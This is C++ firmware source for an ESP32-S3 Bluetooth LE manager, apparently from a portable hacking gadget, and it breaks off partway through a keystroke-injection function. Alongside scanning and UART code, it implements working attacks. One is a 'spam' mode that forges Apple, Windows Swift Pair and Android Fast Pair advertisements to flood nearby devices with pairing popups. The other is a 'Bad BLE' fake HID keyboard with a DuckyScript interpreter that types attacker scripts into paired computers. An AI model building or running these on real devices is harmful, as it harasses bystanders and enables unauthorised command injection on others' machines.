#include "bt_mgr.h"

#include <algorithm>
#include <cstdio>
#include <cstring>

#include "esp_log.h"
#include "esp_random.h"
#include "esp_timer.h"
#include "freertos/FreeRTOS.h"
#include "freertos/semphr.h"
#include "freertos/task.h"
#include "host/ble_att.h"
#include "host/ble_gap.h"
#include "host/ble_hs.h"
#include "host/ble_hs_adv.h"
#include "host/ble_hs_mbuf.h"
#include "host/ble_sm.h"
#include "host/ble_store.h"
#include "host/ble_uuid.h"
#include "host/util/util.h"
#include "nimble/nimble_port.h"
#include "nimble/nimble_port_freertos.h"
#include "os/os_mbuf.h"
#include "services/gap/ble_svc_gap.h"
#include "services/gatt/ble_svc_gatt.h"
#include "esp_attr.h"

static const char *TAG = "bt";

/* Nordic UART Service UUIDs (little-endian byte order for BLE_UUID128_INIT). */
static const ble_uuid128_t NUS_SVC =
    BLE_UUID128_INIT(0x9e, 0xca, 0xdc, 0x24, 0x0e, 0xe5, 0xa9, 0xe0, 0x93, 0xf3, 0xa3, 0xb5, 0x01, 0x00, 0x40, 0x6e);
static const ble_uuid128_t NUS_RX = /* phone -> device (write) */
    BLE_UUID128_INIT(0x9e, 0xca, 0xdc, 0x24, 0x0e, 0xe5, 0xa9, 0xe0, 0x93, 0xf3, 0xa3, 0xb5, 0x02, 0x00, 0x40, 0x6e);
static const ble_uuid128_t NUS_TX = /* device -> phone (notify) */
    BLE_UUID128_INIT(0x9e, 0xca, 0xdc, 0x24, 0x0e, 0xe5, 0xa9, 0xe0, 0x93, 0xf3, 0xa3, 0xb5, 0x03, 0x00, 0x40, 0x6e);

static bool s_ready;
static uint8_t s_own_addr_type;
static SemaphoreHandle_t s_lock;

/* scan */
static EXT_RAM_BSS_ATTR bt_dev_t s_devs[BT_MAX_DEVS];
static int s_ndev;
static volatile bool s_scanning;
static volatile uint32_t s_scan_gen;

/* peripheral / NUS */
static volatile bool s_periph;
static volatile bool s_connected;
static uint16_t s_conn_handle;
static uint16_t s_tx_handle;
static char s_name[32] = "esp32-s3-ble";
static EXT_RAM_BSS_ATTR char s_rx[BT_RX_BUF];
static size_t s_rx_len;
static volatile uint32_t s_rx_gen;

/* broadcast */
static volatile bool s_broadcast;
static volatile uint32_t s_bcast_count;
static TaskHandle_t s_bcast_task;

/* advertisement spam */
static volatile bool s_spam;
static int s_spam_mode;
static volatile uint32_t s_spam_count;
static TaskHandle_t s_spam_task;

/* Bad BLE (HID keyboard / DuckyScript) */
static volatile bool s_badble;
static volatile int s_badble_state;
static volatile bool s_badble_notify;
static uint16_t s_badble_conn = 0xFFFF;
static uint16_t s_hid_report_handle;
static uint32_t s_badble_keys;
static uint32_t s_badble_total;
static TaskHandle_t s_badble_task;
static char s_badble_name[32] = "BLE Keyboard";
static EXT_RAM_BSS_ATTR char s_badble_script[1024];

struct Lock {
    Lock() { xSemaphoreTakeRecursive(s_lock, portMAX_DELAY); }
    ~Lock() { xSemaphoreGiveRecursive(s_lock); }
};

/* ---------------- GATT server (NUS) ---------------- */

static int gatt_access(uint16_t, uint16_t, struct ble_gatt_access_ctxt *ctxt, void *)
{
    if (ctxt->op == BLE_GATT_ACCESS_OP_WRITE_CHR) {
        uint8_t buf[256];
        uint16_t len = 0;
        if (ble_hs_mbuf_to_flat(ctxt->om, buf, sizeof(buf) - 1, &len) == 0 && len) {
            Lock l;
            /* keep the newest text if the console fills up */
            if (s_rx_len + len + 1 >= sizeof(s_rx)) {
                size_t drop = sizeof(s_rx) / 2;
                memmove(s_rx, s_rx + drop, s_rx_len - drop);
                s_rx_len -= drop;
            }
            memcpy(s_rx + s_rx_len, buf, len);
            s_rx_len += len;
            if (s_rx_len == 0 || s_rx[s_rx_len - 1] != '\n') s_rx[s_rx_len++] = '\n';
            s_rx[s_rx_len] = 0;
            s_rx_gen = s_rx_gen + 1;
        }
    }
    return 0;
}

static struct ble_gatt_chr_def s_chrs[3];
static struct ble_gatt_svc_def s_svcs[2];

static void gatt_build(void)
{
    s_chrs[0].uuid = &NUS_RX.u;
    s_chrs[0].access_cb = gatt_access;
    s_chrs[0].flags = BLE_GATT_CHR_F_WRITE | BLE_GATT_CHR_F_WRITE_NO_RSP;
    s_chrs[1].uuid = &NUS_TX.u;
    s_chrs[1].access_cb = gatt_access;
    s_chrs[1].flags = BLE_GATT_CHR_F_NOTIFY;
    s_chrs[1].val_handle = &s_tx_handle;
    /* s_chrs[2] left zeroed = terminator */

    s_svcs[0].type = BLE_GATT_SVC_TYPE_PRIMARY;
    s_svcs[0].uuid = &NUS_SVC.u;
    s_svcs[0].characteristics = s_chrs;
    /* s_svcs[1] left zeroed = terminator */
}

/* ---------------- advertising ---------------- */

static int periph_gap_event(struct ble_gap_event *event, void *);

static void advertise_nus(void)
{
    struct ble_hs_adv_fields fields = {};
    fields.flags = BLE_HS_ADV_F_DISC_GEN | BLE_HS_ADV_F_BREDR_UNSUP;
    fields.name = (uint8_t *)s_name;
    fields.name_len = strlen(s_name);
    fields.name_is_complete = 1;
    fields.uuids128 = &NUS_SVC;
    fields.num_uuids128 = 1;
    fields.uuids128_is_complete = 1;
    if (ble_gap_adv_set_fields(&fields) != 0) {
        /* name + 128-bit UUID can overflow 31 bytes; fall back to name only */
        struct ble_hs_adv_fields f2 = {};
        f2.flags = BLE_HS_ADV_F_DISC_GEN | BLE_HS_ADV_F_BREDR_UNSUP;
        f2.name = (uint8_t *)s_name;
        f2.name_len = strlen(s_name);
        f2.name_is_complete = 1;
        ble_gap_adv_set_fields(&f2);
    }

    struct ble_gap_adv_params adv = {};
    adv.conn_mode = BLE_GAP_CONN_MODE_UND;
    adv.disc_mode = BLE_GAP_DISC_MODE_GEN;
    ble_gap_adv_start(s_own_addr_type, nullptr, BLE_HS_FOREVER, &adv, periph_gap_event, nullptr);
}

static int periph_gap_event(struct ble_gap_event *event, void *)
{
    switch (event->type) {
    case BLE_GAP_EVENT_CONNECT:
        if (event->connect.status == 0) {
            s_conn_handle = event->connect.conn_handle;
            s_connected = true;
        } else if (s_periph) {
            advertise_nus();
        }
        break;
    case BLE_GAP_EVENT_DISCONNECT:
        s_connected = false;
        if (s_periph) advertise_nus();
        break;
    case BLE_GAP_EVENT_ADV_COMPLETE:
        if (s_periph) advertise_nus();
        break;
    default:
        break;
    }
    return 0;
}

/* ---------------- scanning (observer) ---------------- */

static int find_dev(const uint8_t be_addr[6])
{
    for (int i = 0; i < s_ndev; i++)
        if (memcmp(s_devs[i].addr, be_addr, 6) == 0) return i;
    return -1;
}

static void handle_report(const struct ble_gap_disc_desc *d)
{
    uint8_t be[6];
    for (int i = 0; i < 6; i++) be[i] = d->addr.val[5 - i]; /* val is little-endian */

    struct ble_hs_adv_fields f;
    bool parsed = ble_hs_adv_parse_fields(&f, d->data, d->length_data) == 0;

    Lock l;
    int idx = find_dev(be);
    if (idx < 0) {
        if (s_ndev >= BT_MAX_DEVS) return;
        idx = s_ndev++;
        memset(&s_devs[idx], 0, sizeof(s_devs[idx]));
        memcpy(s_devs[idx].addr, be, 6);
    }
    bt_dev_t &e = s_devs[idx];
    e.addr_type = d->addr.type == BLE_ADDR_PUBLIC ? 0 : 1;
    e.random_private = d->addr.type == BLE_ADDR_RANDOM && (d->addr.val[5] & 0xC0) != 0xC0;
    e.rssi = d->rssi;
    if (d->event_type == BLE_HCI_ADV_RPT_EVTYPE_ADV_IND || d->event_type == BLE_HCI_ADV_RPT_EVTYPE_DIR_IND)
        e.connectable = true;
    e.last_seen_us = esp_timer_get_time();

    if (parsed) {
        if (f.name && f.name_len) {
            int n = std::min<int>(f.name_len, (int)sizeof(e.name) - 1);
            memcpy(e.name, f.name, n);
            e.name[n] = 0;
        }
        if (f.appearance_is_present) e.appearance = f.appearance;
        if (f.mfg_data && f.mfg_data_len >= 2) e.company = f.mfg_data[0] | (f.mfg_data[1] << 8);
        else e.company = 0xFFFF;
        e.n_svc16 = 0;
        for (int i = 0; i < f.num_uuids16 && e.n_svc16 < 4; i++) e.svc16[e.n_svc16++] = f.uuids16[i].value;
    }
    /* keep the latest raw report for the detail view */
    int cp = std::min<int>(d->length_data, (int)sizeof(e.adv));
    memcpy(e.adv, d->data, cp);
    e.adv_len = cp;

    s_scan_gen = s_scan_gen + 1;
}

static int disc_gap_event(struct ble_gap_event *event, void *)
{
    if (event->type == BLE_GAP_EVENT_DISC) handle_report(&event->disc);
    else if (event->type == BLE_GAP_EVENT_DISC_COMPLETE) s_scanning = false;
    return 0;
}

bool bt_scan_start(void)
{
    if (!s_ready || s_scanning || s_broadcast || s_spam || s_badble) return false;
    struct ble_gap_disc_params p = {};
    p.passive = 0;             /* active: also pull scan responses (names) */
    p.filter_duplicates = 0;   /* keep RSSI fresh */
    p.itvl = 0;
    p.window = 0;
    if (ble_gap_disc(s_own_addr_type, BLE_HS_FOREVER, &p, disc_gap_event, nullptr) != 0) return false;
    s_scanning = true;
    return true;
}

void bt_scan_stop(void)
{
    if (ble_gap_disc_active()) ble_gap_disc_cancel();
    s_scanning = false;
}

bool bt_scanning(void) { return s_scanning; }
uint32_t bt_scan_gen(void) { return s_scan_gen; }

int bt_scan_get(bt_dev_t *out, int max)
{
    Lock l;
    int n = std::min(max, s_ndev);
    memcpy(out, s_devs, n * sizeof(bt_dev_t));
    return n;
}

int bt_scan_count(void) { return s_ndev; }

/* ---------------- peripheral ---------------- */

bool bt_peripheral_start(const char *name)
{
    if (!s_ready || s_broadcast || s_spam || s_badble) return false;
    if (name && name[0]) {
        strlcpy(s_name, name, sizeof(s_name));
        ble_svc_gap_device_name_set(s_name);
    }
    if (ble_gap_adv_active()) ble_gap_adv_stop();
    s_periph = true;
    advertise_nus();
    ESP_LOGI(TAG, "advertising NUS as '%s'", s_name);
    return true;
}

void bt_peripheral_stop(void)
{
    s_periph = false;
    if (s_connected) ble_gap_terminate(s_conn_handle, BLE_ERR_REM_USER_CONN_TERM);
    if (ble_gap_adv_active()) ble_gap_adv_stop();
}

bool bt_peripheral_running(void) { return s_periph; }
bool bt_connected(void) { return s_connected; }
const char *bt_peripheral_name(void) { return s_name; }

void bt_peripheral_send(const char *text)
{
    if (!s_connected || !text || !text[0]) return;
    struct os_mbuf *om = ble_hs_mbuf_from_flat(text, strlen(text));
    if (om) ble_gatts_notify_custom(s_conn_handle, s_tx_handle, om);
}

int bt_rx_text(char *out, size_t max)
{
    Lock l;
    size_t n = std::min(max - 1, s_rx_len);
    memcpy(out, s_rx, n);
    out[n] = 0;
    return (int)n;
}

uint32_t bt_rx_gen(void) { return s_rx_gen; }

/* ---------------- broadcast (RF airtime test) ---------------- */

static void bcast_task(void *)
{
    uint8_t mfg[8] = {0xE5, 0x02}; /* arbitrary company id + counter, benign payload */
    while (s_broadcast) {
        if (ble_gap_adv_active()) ble_gap_adv_stop();

        /* fresh static-random address each cycle (top two bits set) */
        uint8_t addr[6];
        esp_fill_random(addr, 6);
        addr[5] |= 0xC0;
        ble_hs_id_set_rnd(addr);

        for (int i = 2; i < 8; i++) mfg[i] = esp_random() & 0xFF;
        struct ble_hs_adv_fields fields = {};
        fields.flags = BLE_HS_ADV_F_BREDR_UNSUP;
        fields.mfg_data = mfg;
        fields.mfg_data_len = sizeof(mfg);
        char nm[16];
        snprintf(nm, sizeof(nm), "RF-%04lX", (unsigned long)(s_bcast_count & 0xFFFF));
        fields.name = (uint8_t *)nm;
        fields.name_len = strlen(nm);
        fields.name_is_complete = 1;
        ble_gap_adv_set_fields(&fields);

        struct ble_gap_adv_params adv = {};
        adv.conn_mode = BLE_GAP_CONN_MODE_NON; /* non-connectable */
        adv.disc_mode = BLE_GAP_DISC_MODE_GEN;
        adv.itvl_min = adv.itvl_max = 0x30; /* ~30 ms */
        if (ble_gap_adv_start(BLE_OWN_ADDR_RANDOM, nullptr, BLE_HS_FOREVER, &adv, periph_gap_event, nullptr) == 0)
            s_bcast_count = s_bcast_count + 1;
        vTaskDelay(pdMS_TO_TICKS(60));
    }
    if (ble_gap_adv_active()) ble_gap_adv_stop();
    s_bcast_task = nullptr;
    vTaskDelete(nullptr);
}

bool bt_broadcast_start(void)
{
    if (!s_ready || s_broadcast || s_spam || s_badble) return false;
    if (s_scanning) bt_scan_stop();
    if (s_periph) bt_peripheral_stop();
    s_bcast_count = 0;
    s_broadcast = true;
    if (xTaskCreatePinnedToCore(bcast_task, "bt_bcast", 3072, nullptr, 4, &s_bcast_task, 0) != pdPASS) {
        s_broadcast = false;
        return false;
    }
    ESP_LOGW(TAG, "BLE broadcast test running");
    return true;
}

void bt_broadcast_stop(void)
{
    s_broadcast = false;
    while (s_bcast_task) vTaskDelay(pdMS_TO_TICKS(10));
}

bool bt_broadcast_running(void) { return s_broadcast; }
uint32_t bt_broadcast_count(void) { return s_bcast_count; }

/* ---------------- advertisement spam ---------------- */

const char *const BT_SPAM_NAMES[BT_SPAM_MODES] = {
    "Apple iOS", "Windows SwiftPair", "Android FastPair", "All",
};

/* Apple proximity pairing: makes iPhones/iPads flash a "connect" card. */
static int spam_build_apple(uint8_t *d)
{
    static const uint16_t MODELS[] = {
        0x0220, 0x0e20, 0x0a20, 0x0f20, 0x1320, 0x0320, 0x0b20, 0x0620,
        0x0920, 0x1020, 0x0520, 0x0c20, 0x1120, 0x1420, 0x0e20, 0x0055,
    };
    uint16_t model = MODELS[esp_random() % (sizeof(MODELS) / sizeof(MODELS[0]))];
    int n = 0;
    d[n++] = 0x1e;                    /* AD length: 30 */
    d[n++] = 0xff;                    /* manufacturer specific */
    d[n++] = 0x4c; d[n++] = 0x00;     /* Apple */
    d[n++] = 0x07;                    /* continuity: proximity pairing */
    d[n++] = 0x19;                    /* message length */
    d[n++] = 0x07;                    /* device flags */
    d[n++] = (uint8_t)(model >> 8);
    d[n++] = (uint8_t)model;
    d[n++] = 0x55;                    /* status */
    while (n < 31) d[n++] = esp_random() & 0xFF;
    return 31;
}

/* Microsoft Swift Pair: Windows "new Bluetooth device found" toast. */
static int spam_build_swiftpair(uint8_t *d)
{
    char name[10];
    snprintf(name, sizeof(name), "PC-%04lX", (unsigned long)(esp_random() & 0xFFFF));
    int L = (int)strlen(name);
    int n = 0;
    d[n++] = (uint8_t)(6 + L);        /* AD length */
    d[n++] = 0xff;                    /* manufacturer specific */
    d[n++] = 0x06; d[n++] = 0x00;     /* Microsoft */
    d[n++] = 0x03; d[n++] = 0x00; d[n++] = 0x80; /* Swift Pair beacon */
    memcpy(d + n, name, L); n += L;
    return n;
}

/* Google Fast Pair: Android "device nearby" half-sheet. */
static int spam_build_fastpair(uint8_t *d)
{
    static const uint32_t MODELS[] = {
        0xcd8256, 0x0000f0, 0x821f66, 0x92bbbd, 0x9aecc0, 0x000047, 0x140a02,
        0x0c0b67, 0x05a963, 0x02aa91, 0xf52494, 0x718fa4, 0x0002f0, 0x00000a,
    };
    uint32_t model = MODELS[esp_random() % (sizeof(MODELS) / sizeof(MODELS[0]))];
    int n = 0;
    d[n++] = 0x02; d[n++] = 0x01; d[n++] = 0x06;            /* flags */
    d[n++] = 0x06; d[n++] = 0x16; d[n++] = 0x2c; d[n++] = 0xfe; /* service data: Fast Pair */
    d[n++] = (uint8_t)(model >> 16);
    d[n++] = (uint8_t)(model >> 8);
    d[n++] = (uint8_t)model;
    d[n++] = 0x02; d[n++] = 0x0a; d[n++] = (uint8_t)(esp_random() % 0x0a); /* tx power */
    return n;
}

static void spam_task(void *)
{
    uint8_t data[31];
    int rot = 0;
    while (s_spam) {
        if (ble_gap_adv_active()) ble_gap_adv_stop();

        uint8_t addr[6];
        esp_fill_random(addr, 6);
        addr[5] |= 0xC0; /* static random address */
        ble_hs_id_set_rnd(addr);

        int mode = s_spam_mode;
        if (mode == BT_SPAM_ALL) mode = (rot++) % 3;
        int len;
        switch (mode) {
        case BT_SPAM_APPLE:     len = spam_build_apple(data); break;
        case BT_SPAM_SWIFTPAIR: len = spam_build_swiftpair(data); break;
        default:                len = spam_build_fastpair(data); break;
        }

        if (ble_gap_adv_set_data(data, len) == 0) {
            struct ble_gap_adv_params adv = {};
            adv.conn_mode = BLE_GAP_CONN_MODE_UND; /* connectable: needed for the popup */
            adv.disc_mode = BLE_GAP_DISC_MODE_GEN;
            adv.itvl_min = adv.itvl_max = 0x20;    /* ~20 ms */
            if (ble_gap_adv_start(BLE_OWN_ADDR_RANDOM, nullptr, BLE_HS_FOREVER, &adv,
                                  periph_gap_event, nullptr) == 0)
                s_spam_count = s_spam_count + 1;
        }
        vTaskDelay(pdMS_TO_TICKS(30));
    }
    if (ble_gap_adv_active()) ble_gap_adv_stop();
    s_spam_task = nullptr;
    vTaskDelete(nullptr);
}

bool bt_spam_start(int mode)
{
    if (!s_ready || s_spam || s_badble) return false;
    if (mode < 0 || mode >= BT_SPAM_MODES) mode = BT_SPAM_ALL;
    if (s_scanning) bt_scan_stop();
    if (s_periph) bt_peripheral_stop();
    if (s_broadcast) bt_broadcast_stop();
    s_spam_mode = mode;
    s_spam_count = 0;
    s_spam = true;
    if (xTaskCreatePinnedToCore(spam_task, "bt_spam", 4096, nullptr, 4, &s_spam_task, 0) != pdPASS) {
        s_spam = false;
        return false;
    }
    ESP_LOGW(TAG, "BLE spam running, mode %d", mode);
    return true;
}

void bt_spam_stop(void)
{
    s_spam = false;
    while (s_spam_task) vTaskDelay(pdMS_TO_TICKS(10));
}

bool bt_spam_running(void) { return s_spam; }
uint32_t bt_spam_count(void) { return s_spam_count; }
int bt_spam_mode(void) { return s_spam_mode; }

/* ================= Bad BLE: HID keyboard + DuckyScript ================= */

/* Boot keyboard report map: 8-byte input report (modifier, reserved, 6 keycodes). */
static const uint8_t HID_REPORT_MAP[] = {
    0x05, 0x01, 0x09, 0x06, 0xA1, 0x01, 0x85, 0x01,
    0x05, 0x07, 0x19, 0xE0, 0x29, 0xE7, 0x15, 0x00,
    0x25, 0x01, 0x75, 0x01, 0x95, 0x08, 0x81, 0x02,
    0x95, 0x01, 0x75, 0x08, 0x81, 0x01,
    0x95, 0x06, 0x75, 0x08, 0x15, 0x00, 0x25, 0x65,
    0x05, 0x07, 0x19, 0x00, 0x29, 0x65, 0x81, 0x00,
    0xC0,
};

static const ble_uuid16_t UUID_HID_SVC = BLE_UUID16_INIT(0x1812);
static const ble_uuid16_t UUID_DIS_SVC = BLE_UUID16_INIT(0x180A);
static const ble_uuid16_t UUID_BAT_SVC = BLE_UUID16_INIT(0x180F);
static const ble_uuid16_t UUID_REPORT_MAP = BLE_UUID16_INIT(0x2A4B);
static const ble_uuid16_t UUID_HID_INFO = BLE_UUID16_INIT(0x2A4A);
static const ble_uuid16_t UUID_HID_CP = BLE_UUID16_INIT(0x2A4C);
static const ble_uuid16_t UUID_PROTO_MODE = BLE_UUID16_INIT(0x2A4E);
static const ble_uuid16_t UUID_REPORT = BLE_UUID16_INIT(0x2A4D);
static const ble_uuid16_t UUID_RPT_REF = BLE_UUID16_INIT(0x2908);
static const ble_uuid16_t UUID_PNP_ID = BLE_UUID16_INIT(0x2A50);
static const ble_uuid16_t UUID_BAT_LVL = BLE_UUID16_INIT(0x2A19);

static int hid_access(uint16_t, uint16_t, struct ble_gatt_access_ctxt *ctxt, void *)
{
    uint16_t u = 0;
    if (ctxt->op == BLE_GATT_ACCESS_OP_READ_CHR) u = ble_uuid_u16(ctxt->chr->uuid);
    else if (ctxt->op == BLE_GATT_ACCESS_OP_READ_DSC) u = ble_uuid_u16(ctxt->dsc->uuid);
    else return 0; /* writes to HID control point / protocol mode: accept and ignore */

    static const uint8_t hid_info[] = {0x11, 0x01, 0x00, 0x03};      /* bcdHID 1.11, country 0, flags */
    static const uint8_t pnp[] = {0x02, 0xAC, 0x05, 0x2C, 0x02, 0x00, 0x01}; /* USB-IF, Apple VID, generic kbd */
    static const uint8_t rpt_ref[] = {0x01, 0x01};                    /* report id 1, type input */
    static const uint8_t proto_mode[] = {0x01};                       /* report protocol */
    static const uint8_t batt[] = {100};
    static const uint8_t empty[8] = {0};

    const uint8_t *d = nullptr;
    int n = 0;
    switch (u) {
    case 0x2A4B: d = HID_REPORT_MAP; n = sizeof(HID_REPORT_MAP); break;
    case 0x2A4A: d = hid_info; n = sizeof(hid_info); break;
    case 0x2A50: d = pnp; n = sizeof(pnp); break;
    case 0x2908: d = rpt_ref; n = sizeof(rpt_ref); break;
    case 0x2A4E: d = proto_mode; n = sizeof(proto_mode); break;
    case 0x2A19: d = batt; n = sizeof(batt); break;
    case 0x2A4D: d = empty; n = sizeof(empty); break;
    default: return BLE_ATT_ERR_UNLIKELY;
    }
    return os_mbuf_append(ctxt->om, d, n) == 0 ? 0 : BLE_ATT_ERR_INSUFFICIENT_RES;
}

static struct ble_gatt_chr_def s_hid_chrs[6];
static struct ble_gatt_dsc_def s_rpt_dscs[2];
static struct ble_gatt_chr_def s_dis_chrs[2];
static struct ble_gatt_chr_def s_bat_chrs[2];
static struct ble_gatt_svc_def s_hid_svcs[4];

static void badble_gatt_build(void)
{
    s_rpt_dscs[0].uuid = &UUID_RPT_REF.u;
    s_rpt_dscs[0].att_flags = BLE_ATT_F_READ;
    s_rpt_dscs[0].access_cb = hid_access;

    int i = 0;
    s_hid_chrs[i].uuid = &UUID_REPORT_MAP.u;
    s_hid_chrs[i].access_cb = hid_access;
    s_hid_chrs[i].flags = BLE_GATT_CHR_F_READ | BLE_GATT_CHR_F_READ_ENC;
    i++;
    s_hid_chrs[i].uuid = &UUID_HID_INFO.u;
    s_hid_chrs[i].access_cb = hid_access;
    s_hid_chrs[i].flags = BLE_GATT_CHR_F_READ;
    i++;
    s_hid_chrs[i].uuid = &UUID_HID_CP.u;
    s_hid_chrs[i].access_cb = hid_access;
    s_hid_chrs[i].flags = BLE_GATT_CHR_F_WRITE_NO_RSP;
    i++;
    s_hid_chrs[i].uuid = &UUID_PROTO_MODE.u;
    s_hid_chrs[i].access_cb = hid_access;
    s_hid_chrs[i].flags = BLE_GATT_CHR_F_READ | BLE_GATT_CHR_F_WRITE_NO_RSP;
    i++;
    s_hid_chrs[i].uuid = &UUID_REPORT.u;
    s_hid_chrs[i].access_cb = hid_access;
    s_hid_chrs[i].flags = BLE_GATT_CHR_F_READ | BLE_GATT_CHR_F_NOTIFY | BLE_GATT_CHR_F_READ_ENC;
    s_hid_chrs[i].val_handle = &s_hid_report_handle;
    s_hid_chrs[i].descriptors = s_rpt_dscs;
    /* s_hid_chrs[5] = terminator */

    s_dis_chrs[0].uuid = &UUID_PNP_ID.u;
    s_dis_chrs[0].access_cb = hid_access;
    s_dis_chrs[0].flags = BLE_GATT_CHR_F_READ;

    s_bat_chrs[0].uuid = &UUID_BAT_LVL.u;
    s_bat_chrs[0].access_cb = hid_access;
    s_bat_chrs[0].flags = BLE_GATT_CHR_F_READ | BLE_GATT_CHR_F_NOTIFY;

    s_hid_svcs[0].type = BLE_GATT_SVC_TYPE_PRIMARY;
    s_hid_svcs[0].uuid = &UUID_HID_SVC.u;
    s_hid_svcs[0].characteristics = s_hid_chrs;
    s_hid_svcs[1].type = BLE_GATT_SVC_TYPE_PRIMARY;
    s_hid_svcs[1].uuid = &UUID_DIS_SVC.u;
    s_hid_svcs[1].characteristics = s_dis_chrs;
    s_hid_svcs[2].type = BLE_GATT_SVC_TYPE_PRIMARY;
    s_hid_svcs[2].uuid = &UUID_BAT_SVC.u;
    s_hid_svcs[2].characteristics = s_bat_chrs;
    /* s_hid_svcs[3] = terminator */
}

/* ---- US-layout ASCII -> HID usage (modifier bit 0x02 = left shift) ---- */
static bool ascii_to_hid(char c, uint8_t *mod, uint8_t *key)
{
    *mod = 0;
    *key = 0;
    if (c >= 'a' && c <= 'z') { *key = 0x04 + (c - 'a'); return true; }
    if (c >= 'A' && c <= 'Z') { *mod = 0x02; *key = 0x04 + (c - 'A'); return true; }
    if (c >= '1' && c <= '9') { *key = 0x1E + (c - '1'); return true; }
    switch (c) {
    case '0': *key = 0x27; return true;
    case ' ': *key = 0x2C; return true;
    case '\n': *key = 0x28; return true;
    case '\t': *key = 0x2B; return true;
    case '-': *key = 0x2D; return true;
    case '=': *key = 0x2E; return true;
    case '[': *key = 0x2F; return true;
    case ']': *key = 0x30; return true;
    case '\\': *key = 0x31; return true;
    case ';': *key = 0x33; return true;
    case '\'': *key = 0x34; return true;
    case '`': *key = 0x35; return true;
    case ',': *key = 0x36; return true;
    case '.': *key = 0x37; return true;
    case '/': *key = 0x38; return true;
    case '!': *mod = 0x02; *key = 0x1E; return true;
    case '@': *mod = 0x02; *key = 0x1F; return true;
    case '#': *mod = 0x02; *key = 0x20; return true;
    case '$': *mod = 0x02; *key = 0x21; return true;
    case '%': *mod = 0x02; *key = 0x22; return true;
    case '^': *mod = 0x02; *key = 0x23; return true;
    case '&': *mod = 0x02; *key = 0x24; return true;
    case '*': *mod = 0x02; *key = 0x25; return true;
    case '(': *mod = 0x02; *key = 0x26; return true;
    case ')': *mod = 0x02; *key = 0x27; return true;
    case '_': *mod = 0x02; *key = 0x2D; return true;
    case '+': *mod = 0x02; *key = 0x2E; return true;
    case '{': *mod = 0x02; *key = 0x2F; return true;
    case '}': *mod = 0x02; *key = 0x30; return true;
    case '|': *mod = 0x02; *key = 0x31; return true;
    case ':': *mod = 0x02; *key = 0x33; return true;
    case '"': *mod = 0x02; *key = 0x34; return true;
    case '~': *mod = 0x02; *key = 0x35; return true;
    case '<': *mod = 0x02; *key = 0x36; return true;
    case '>': *mod = 0x02; *key = 0x37; return true;
    case '?': *mod = 0x02; *key = 0x38; return true;
    }
    return false;
}

/* DuckyScript key token -> modifier bit and/or keycode. */
static bool ducky_key(const char *t, uint8_t *mod, uint8_t *key)
{
    if (!strcasecmp(t, "GUI") || !strcasecmp(t, "WINDOWS") || !strcasecmp(t, "WIN") ||
        !strcasecmp(t, "COMMAND") || !strcasecmp(t, "META")) { *mod |= 0x08; return true; }
    if (!strcasecmp(t, "CTRL") || !strcasecmp(t, "CONTROL")) { *mod |= 0x01; return true; }
    if (!strcasecmp(t, "SHIFT")) { *mod |= 0x02; return true; }
    if (!strcasecmp(t, "ALT") || !strcasecmp(t, "OPTION")) { *mod |= 0x04; return true; }
    if (!strcasecmp(t, "ENTER") || !strcasecmp(t, "RETURN")) { *key = 0x28; return true; }
    if (!strcasecmp(t, "ESC") || !strcasecmp(t, "ESCAPE")) { *key = 0x29; return true; }
    if (!strcasecmp(t, "TAB")) { *key = 0x2B; return true; }
    if (!strcasecmp(t, "SPACE")) { *key = 0x2C; return true; }
    if (!strcasecmp(t, "BACKSPACE")) { *key = 0x2A; return true; }
    if (!strcasecmp(t, "DELETE") || !strcasecmp(t, "DEL")) { *key = 0x4C; return true; }
    if (!strcasecmp(t, "INSERT")) { *key = 0x49; return true; }
    if (!strcasecmp(t, "UP") || !strcasecmp(t, "UPARROW")) { *key = 0x52; return true; }
    if (!strcasecmp(t, "DOWN") || !strcasecmp(t, "DOWNARROW")) { *key = 0x51; return true; }
    if (!strcasecmp(t, "LEFT") || !strcasecmp(t, "LEFTARROW")) { *key = 0x50; return true; }
    if (!strcasecmp(t, "RIGHT") || !strcasecmp(t, "RIGHTARROW")) { *key = 0x4F; return true; }
    if (!strcasecmp(t, "HOME")) { *key = 0x4A; return true; }
    if (!strcasecmp(t, "END")) { *key = 0x4D; return true; }
    if (!strcasecmp(t, "PAGEUP")) { *key = 0x4B; return true; }
    if (!strcasecmp(t, "PAGEDOWN")) { *key = 0x4E; return true; }
    if (!strcasecmp(t, "CAPSLOCK")) { *key = 0x39; return true; }
    if ((t[0] == 'F' || t[0] == 'f') && t[1]) {
        int num = atoi(t + 1);
        if (num >= 1 && num <= 12) { *key = 0x3A + (num - 1); return true; }
    }
    if (t[0] && !t[1]) { uint8_t m2, k2; if (ascii_to_hid(t[0], &m2, &k2)) { *mod |= m2; *key = k2; return true; } }
    return false;
}

static void hid_send(uint8_t mod, uint8_t key)
{
    if (s_badble_conn == 0xFFFF) return;
    uint8_t rpt[8] = {mod, 0, key, 0, 0, 0, 0, 0};
    struct os_mbuf *om = ble_hs_mbuf_from_flat(rpt, sizeof(rpt));
    if (om) ble_gatts_notify_custom(s_badble_conn, s_hid_report_handle, om);
}

static void hid_tap(uint8_t mod, uint8_t key)
{
    hid_send(mod, key);
    vTaskDelay(pdMS_TO_TICKS(9));
    hid_send(0, 0);
    vTaskDelay(pdMS_TO_TICKS(9));
}

static void badble_delay(int ms)
{
    for (int i = 0; i < ms / 20 && s_badble; i++) vTaskDelay(pdMS_TO_TICKS(20));
}

static int skip_token(const char *s)
{
    int i = 0;
    while (s[i] && s[i] != ' ') i++;
    while (s[i] == ' ') i++;
    return i;
}

static void badble_task(void *)
{
    /* Wait for the host to pair and subscribe to the input report. */
    while (s_badble && !s_badble_notify) vTaskDelay(pdMS_TO_TICKS(100));
    if (s_badble) {
        s_badble_state = BADBLE_RUNNING;
        vTaskDelay(pdMS_TO_TICKS(600)); /* let the host settle after subscribe */
    }

    int default_delay = 0;
    const char *p = s_badble_script;
    char line[256];
    while (s_badble && *p) {
        int li = 0;
        while (*p && *p != '\n' && li < (int)sizeof(line) - 1) {
            if (*p != '\r') line[li++] = *p;
            p++;
        }
        if (*p == '\n') p++;
        line[li] = 0;

        char *s = line;
        while (*s == ' ' || *s == '\t') s++;
        if (!*s) continue;

        if (!strncasecmp(s, "REM", 3)) continue;
        if (!strncasecmp(s, "DEFAULTDELAY", 12)) { default_delay = atoi(s + skip_token(s)); continue; }
        if (!strncasecmp(s, "DEFAULT_DELAY", 13)) { default_delay = atoi(s + skip_token(s)); continue; }
        if (!strncasecmp(s, "DELAY", 5)) { badble_delay(atoi(s + skip_token(s))); continue; }
        if (!strncasecmp(s, "STRING", 6)) {
            const char *t = s + skip_token(s);
            for (; *t && s_badble; t++) {
                uint8_t m, k;
